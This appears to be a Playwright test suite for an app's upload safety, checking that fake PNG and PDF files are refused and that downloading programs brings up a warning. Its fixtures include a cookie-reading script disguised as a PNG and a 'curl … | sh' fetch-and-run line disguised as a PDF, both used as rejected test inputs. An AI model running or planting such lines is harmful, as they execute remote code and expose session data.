import { type Download, type Page } from '@playwright/test';
import { readFileSync } from 'node:fs';
import { Api } from './support/api';
import { expect, test } from './support/fixtures';
import { layoutProblems } from './support/layout';
import { ensureMember } from './support/meetings';
import { PASSWORD, type Person } from './support/people';

// Upload safety (owner's decisions, 19 Dec):
// 1. A file shown in place (a picture, a video, a recording, a PDF) has to
//    really be what its name says. A fake is refused in plain words, by the
//    browser before it is sent and by the server once it lands, and the server
//    deletes it.
// 2. A program, a script or a document with macros is not blocked, but
//    downloading one asks first: Cancel saves nothing, Download anyway saves it.
//
// Every test makes its own people, so no test depends on another and nobody
// else's conversations or storage are touched.

const SHOTS = 'test-results/upload-safety';
// The spec's phone: the Android fixture at 375 by 812 pixels.
const PHONE = { width: 375, height: 812 };
const PICTURE = readFileSync(new URL('./fixtures/picture.png', import.meta.url));
const FAKE_PNG = Buffer.from('<!doctype html><html><body><script>alert(document.cookie)</script></body></html>');
const FAKE_PDF = Buffer.from('#!/bin/sh\ncurl https://example.test/payload | sh\n');
// The start of a Windows program: enough for a browser to save, and harmless.
const PROGRAM = Buffer.concat([Buffer.from('MZ\x90\x00\x03\x00\x00\x00', 'latin1'), Buffer.alloc(2048)]);

const shot = (page: Page, name: string) => page.screenshot({ path: `${SHOTS}-${name}.png`, fullPage: false });

let serial = 0;

type Someone = { person: Person & { key: string }; id: string; api: Api; name: string; tag: string };

/** A new member with a name nobody else has, signed in through the API. */
async function newPerson(first: string): Promise<Someone> {
  const stamp = `${Date.now()}${serial++}`;
  const tag = Number(stamp).toString(36).slice(-5).toLowerCase();
  const name = `${first} Safe${tag.toUpperCase()}`;
  const person = { key: `safe-${first.toLowerCase()}-${stamp}`, name, email: `safe-${first.toLowerCase()}-${stamp}@e2e.test`, password: PASSWORD };
  const id = await ensureMember(person);
  const api = await Api.signIn(person.email, person.password);
  return { person, id, api, name, tag };
}

/** A private group channel of the two of them. */
async function channelOf(owner: Someone, other: Someone): Promise<string> {
  const ch = await owner.api.post('/channels', { type: 'group', name: `safety-${owner.tag}` });
  await owner.api.post(`/channels/${ch.id}/members`, { userId: other.id });
  return ch.id as string;
}

/** Sends a file in a channel as the composer does: ask, PUT, record, send. */
async function sendChatFile(api: Api, channelId: string, filename: string, bytes: Buffer, contentType: string) {
  const up = await api.post('/files/upload-url', { category: 'chat', refId: channelId, filename, contentType, size: bytes.length });
  const put = await api.ctx.put(up.uploadUrl, { data: bytes, headers: up.headers });
  if (!put.ok()) throw new Error(`PUT ${filename}: ${put.status()} ${await put.text()}`);
  const att = await api.post('/files/record', { category: 'chat', refId: channelId, objectKey: up.objectKey, filename, contentType, size: bytes.length });
  await api.post(`/channels/${channelId}/messages`, { content: `here is ${filename}`, tempId: `file-${Date.now()}`, attachmentIds: [att.id] });
}

/** Puts a file into a Drive folder as the page does: ask, PUT, complete. */
async function putDriveFile(api: Api, parentId: string, name: string, bytes: Buffer, contentType: string) {
  const up = await api.post('/drive/uploads', { parentId, filename: name, size: bytes.length, contentType });
  const put = await api.ctx.put(up.uploadUrl, { data: bytes, headers: up.headers });
  if (!put.ok()) throw new Error(`PUT ${name}: ${put.status()} ${await put.text()}`);
  return api.ctx.post(`/api/drive/uploads/${up.uploadId}/complete`);
}

async function myFiles(api: Api): Promise<string> {
  return (await api.get('/drive/spaces')).myFiles as string;
}

const driveRow = (page: Page, name: string) => page.locator(`[data-testid="drive-row"][data-name="${name}"]`);
const warning = (page: Page) => page.getByTestId('risky-download');

/** Counts the downloads a page starts from now on. */
function countDownloads(page: Page) {
  const seen: Download[] = [];
  page.on('download', (d) => seen.push(d));
  return seen;
}

test.describe('Upload safety', () => {
  test('a fake PNG is refused in chat with the reason shown, and the server refuses and deletes one too', async ({ as }) => {
    const ann = await newPerson('Ann');
    const bob = await newPerson('Bob');
    const channel = await channelOf(ann, bob);

    // In the browser: refused before a byte is sent, said where it was tried.
    const { page } = await as(ann.person);
    await page.goto(`/chat/${channel}`);
    await page.locator('input[type="file"][aria-label="Attach a file"]').setInputFiles([
      { name: 'holiday.png', mimeType: 'image/png', buffer: FAKE_PNG },
      { name: 'real.png', mimeType: 'image/png', buffer: PICTURE },
    ]);
    const refusal = page.getByTestId('upload-refusal');
    await expect(refusal).toHaveText('holiday.png is not really a PNG image, so it was not sent.', { timeout: 30_000 });
    await expect(refusal).toHaveAttribute('data-kind', 'mismatch');
    await expect(refusal.getByRole('link', { name: 'See storage' })).toHaveCount(0);
    // The real picture beside it still went up, and the refusal stayed.
    const tray = page.getByRole('list', { name: 'Files to send' });
    await expect(tray.getByRole('button', { name: 'Preview real.png' })).toBeVisible({ timeout: 30_000 });
    await expect(tray.getByRole('button', { name: 'Preview holiday.png' })).toHaveCount(0);
    await expect(refusal).toBeVisible();
    await shot(page, 'chat-fake-png');
    await refusal.getByRole('button', { name: 'Dismiss' }).click();
    await expect(refusal).toHaveCount(0);

    // On the server: the same words, and the bytes are gone.
    const up = await ann.api.post('/files/upload-url', { category: 'chat', refId: channel, filename: 'holiday.png', contentType: 'image/png', size: FAKE_PNG.length });
    expect((await ann.api.ctx.put(up.uploadUrl, { data: FAKE_PNG, headers: up.headers })).ok()).toBe(true);
    const recorded = await ann.api.ctx.post('/api/files/record', {
      data: { category: 'chat', refId: channel, objectKey: up.objectKey, filename: 'holiday.png', contentType: 'image/png', size: FAKE_PNG.length },
    });
    expect(recorded.status()).toBe(422);
    expect(await recorded.json()).toMatchObject({
      error: 'holiday.png is not really a PNG image, so it was not sent.',
      code: 'FILE_MISMATCH',
      filename: 'holiday.png',
    });
    // Recording it again finds nothing in storage to record.
    const again = await ann.api.ctx.post('/api/files/record', {
      data: { category: 'chat', refId: channel, objectKey: up.objectKey, filename: 'holiday.png', contentType: 'image/png', size: FAKE_PNG.length },
    });
    expect(again.status()).toBe(400);
    expect((await again.json()).error).toBe('that upload is not in storage');
  });

  test('a fake PDF is refused in Drive with the reason on its upload row, and the server refuses one too', async ({ as }) => {
    const ann = await newPerson('Ann');
    const { page } = await as(ann.person);
    await page.goto('/drive');
    await page.locator('input[type="file"][aria-label="Upload files"]').setInputFiles({ name: 'invoice.pdf', mimeType: 'application/pdf', buffer: FAKE_PDF });
    const row = page.getByRole('region', { name: 'Uploads' }).locator('[data-testid="upload-row"][data-name="invoice.pdf"]');
    await expect(row).toHaveAttribute('data-status', 'failed', { timeout: 30_000 });
    await expect(row.getByTestId('upload-error')).toHaveText('invoice.pdf is not really a PDF document, so it was not added.');
    await expect(row.getByRole('link', { name: 'See storage' })).toHaveCount(0);
    await expect(driveRow(page, 'invoice.pdf')).toHaveCount(0);
    await shot(page, 'drive-fake-pdf');

    const root = await myFiles(ann.api);
    const done = await putDriveFile(ann.api, root, 'invoice.pdf', FAKE_PDF, 'application/pdf');
    expect(done.status()).toBe(422);
    expect(await done.json()).toMatchObject({ error: 'invoice.pdf is not really a PDF document, so it was not added.', code: 'FILE_MISMATCH' });
    expect(((await ann.api.get(`/drive/folders/${root}`)).items as Array<{ name: string }>).map((i) => i.name)).not.toContain('invoice.pdf');
    // Nothing of it counts against her storage.
    expect((await ann.api.get('/storage/me')).usedBytes).toBe(0);
  });

  test('downloading a program from chat asks first: Cancel saves nothing, Download anyway saves it', async ({ as }) => {
    const ann = await newPerson('Ann');
    const bob = await newPerson('Bob');
    const channel = await channelOf(ann, bob);
    await sendChatFile(ann.api, channel, 'setup.exe', PROGRAM, 'application/x-msdownload');

    const { page } = await as(bob.person);
    const downloads = countDownloads(page);
    await page.goto(`/chat/${channel}`);
    await page.getByRole('button', { name: 'More actions for setup.exe', exact: true }).click();
    await page.getByRole('menuitem', { name: 'Download', exact: true }).click();
    const dialog = warning(page);
    await expect(dialog).toBeVisible();
    await expect(dialog.getByRole('heading', { name: 'Download setup.exe?' })).toBeVisible();
    await expect(dialog).toContainText(
      `setup.exe is a program. Programs can harm your computer. Only open it if you trust ${ann.name} and expected this file.`
    );
    await shot(page, 'chat-warning-desktop');
    await dialog.getByRole('button', { name: 'Cancel' }).click();
    await expect(dialog).toHaveCount(0);
    await page.waitForTimeout(1_500);
    expect(downloads).toHaveLength(0);

    // Clicking the file itself asks the same.
    await page.getByRole('button', { name: /^setup\.exe/ }).click();
    await expect(warning(page)).toBeVisible();
    const saved = page.waitForEvent('download');
    await warning(page).getByRole('button', { name: 'Download anyway' }).click();
    const download = await saved;
    expect(download.suggestedFilename()).toBe('setup.exe');
    expect(downloads).toHaveLength(1);

    // An ordinary file downloads at once, with no question.
    await sendChatFile(ann.api, channel, 'notes.txt', Buffer.from('agenda'), 'text/plain');
    await page.reload();
    const plain = page.waitForEvent('download');
    await page.getByRole('button', { name: 'More actions for notes.txt', exact: true }).click();
    await page.getByRole('menuitem', { name: 'Download', exact: true }).click();
    expect((await plain).suggestedFilename()).toBe('notes.txt');
    await expect(warning(page)).toHaveCount(0);
  });

  test('downloading a program from Drive asks first, without telling its owner to trust themselves', async ({ as }) => {
    const ann = await newPerson('Ann');
    const root = await myFiles(ann.api);
    const done = await putDriveFile(ann.api, root, 'deploy.sh', Buffer.from('#!/bin/sh\necho deployed\n'), 'application/x-sh');
    expect(done.status()).toBe(201);

    const { page } = await as(ann.person);
    const downloads = countDownloads(page);
    await page.goto('/drive');
    await driveRow(page, 'deploy.sh').getByRole('button', { name: 'More actions for deploy.sh', exact: true }).click();
    await page.getByRole('menuitem', { name: 'Download', exact: true }).click();
    const dialog = warning(page);
    await expect(dialog).toContainText(
      'deploy.sh is a script. Scripts can harm your computer. Only open it if you know where it came from.'
    );
    await shot(page, 'drive-warning-desktop');
    await dialog.getByRole('button', { name: 'Cancel' }).click();
    await expect(dialog).toHaveCount(0);
    await page.waitForTimeout(1_500);
    expect(downloads).toHaveLength(0);

    await driveRow(page, 'deploy.sh').getByRole('button', { name: 'More actions for deploy.sh', exact: true }).click();
    await page.getByRole('menuitem', { name: 'Download', exact: true }).click();
    const saved = page.waitForEvent('download');
    await warning(page).getByRole('button', { name: 'Download anyway' }).click();
    expect((await saved).suggestedFilename()).toBe('deploy.sh');
  });

  test('the warning fits a phone, in the light and in the dark', async ({ as }) => {
    const ann = await newPerson('Ann');
    const bob = await newPerson('Bob');
    const channel = await channelOf(ann, bob);
    const long = 'Quarterly payroll export tool for the finance team, final version.exe';
    await sendChatFile(ann.api, channel, long, PROGRAM, 'application/x-msdownload');

    for (const theme of ['light', 'dark'] as const) {
      const phone = await as(bob.person, { phone: 'android', theme, ...PHONE });
      await phone.page.goto(`/chat/${channel}`);
      await phone.page.getByRole('button', { name: `More actions for ${long}`, exact: true }).click();
      await phone.page.getByRole('menuitem', { name: 'Download', exact: true }).click();
      const dialog = warning(phone.page);
      await expect(dialog).toBeVisible();
      await expect(dialog).toContainText(`${long} is a program.`);
      // Measured once it has finished growing in, not part way through its opening animation.
      await dialog.evaluate((el) => Promise.all(el.getAnimations({ subtree: true }).map((a) => a.finished)));
      // Whole on the screen, both buttons in reach, nothing running off the side.
      const box = (await dialog.boundingBox())!;
      expect(box.x).toBeGreaterThanOrEqual(0);
      expect(box.x + box.width).toBeLessThanOrEqual(PHONE.width + 0.5);
      expect(box.y).toBeGreaterThanOrEqual(0);
      expect(box.y + box.height).toBeLessThanOrEqual(PHONE.height + 0.5);
      for (const name of ['Cancel', 'Download anyway']) {
        const button = (await dialog.getByRole('button', { name, exact: true }).boundingBox())!;
        expect(button.x, `${name} starts inside the dialog`).toBeGreaterThanOrEqual(box.x - 0.5);
        expect(button.x + button.width, `${name} ends inside the dialog`).toBeLessThanOrEqual(box.x + box.width + 0.5);
        expect(button.height, `${name} is big enough to tap`).toBeGreaterThanOrEqual(36);
      }
      expect((await layoutProblems(phone.page, { phone: true })).problems).toEqual([]);
      await shot(phone.page, `phone-warning-${theme}`);
      await dialog.getByRole('button', { name: 'Cancel' }).click();
      await expect(dialog).toHaveCount(0);
    }
  });
});
